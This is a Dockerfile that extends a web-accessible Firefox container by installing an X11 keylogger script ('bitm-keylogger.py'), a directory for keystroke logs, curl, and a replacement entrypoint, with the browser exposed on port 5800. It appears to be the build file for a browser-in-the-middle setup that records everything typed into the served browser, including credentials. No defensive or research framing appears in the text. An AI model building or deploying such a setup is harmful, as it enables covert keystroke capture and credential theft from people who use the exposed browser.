FROM jlesage/firefox:latest

# Disable Firefox telemetry/data-sharing banner via enterprise policy
RUN mkdir -p /usr/lib/firefox/distribution && \
    printf '{"policies":{"DisableTelemetry":true,"DisableFirefoxStudies":true}}\n' \
        > /usr/lib/firefox/distribution/policies.json

# X11 keylogger (Python + python-xlib, Record extension)
# py3-xlib is in community repo (Alpine)
RUN grep -q 'community' /etc/apk/repositories || \
    echo "http://dl-cdn.alpinelinux.org/alpine/edge/community" >> /etc/apk/repositories
RUN apk add --no-cache python3 py3-xlib curl
COPY ./bitm-keylogger.py /usr/local/bin/bitm-keylogger.py
RUN chmod +x /usr/local/bin/bitm-keylogger.py
RUN mkdir -p /opt/bitm-keylogs

COPY ./entrypoint.sh /entrypoint-patch.sh

EXPOSE 5800

RUN chmod +x /entrypoint-patch.sh

ENTRYPOINT ["/entrypoint-patch.sh"]
